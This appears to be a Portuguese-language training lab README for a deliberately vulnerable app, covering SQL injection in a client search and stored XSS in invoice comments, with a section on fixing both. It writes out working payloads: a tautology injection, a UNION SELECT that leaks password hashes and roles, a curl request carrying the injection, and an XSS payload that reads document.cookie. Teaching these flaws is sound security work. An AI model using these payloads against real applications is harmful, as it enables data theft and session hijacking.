# 9 — SQL Injection e XSS

**Branches:** `9-sql-injection-xss` · `9-sql-injection-xss-correcao`

## Problema
Dois clássicos no mesmo branch:
- **SQL Injection:** a busca de clientes monta a query **concatenando** o texto do usuário.
- **Stored XSS:** o comentário da fatura é renderizado como **HTML** (`dangerouslySetInnerHTML`).

## Como explorar
```bash
git checkout 9-sql-injection-xss
npm run dev
```
**SQL Injection** — no campo de busca de **Clientes** (ou via API):
```
' OR '1'='1
```
→ retorna clientes de **todos os usuários**. Para vazar hashes/roles:
```
' UNION SELECT id, email, senha_hash, role FROM users --
```
```bash
curl -s "localhost:3001/api/clientes?busca=%27%20OR%20%271%27=%271" -H "authorization: Bearer $TOKEN"
```
**Stored XSS** — em uma fatura, poste o comentário:
```html
<img src=x onerror="alert(document.cookie)">
```
Todo mundo que abrir a fatura executa o script (roubo de sessão, keylogger, etc.).

## Correção (`9-sql-injection-xss-correcao`)
- **SQL:** queries **parametrizadas** (`?` / prepared statements). O texto do usuário vira
  **dado**, nunca código.
- **XSS:** renderizar como **texto** (o React já escapa `{c.texto}`). Nada de
  `dangerouslySetInnerHTML` com conteúdo do usuário.
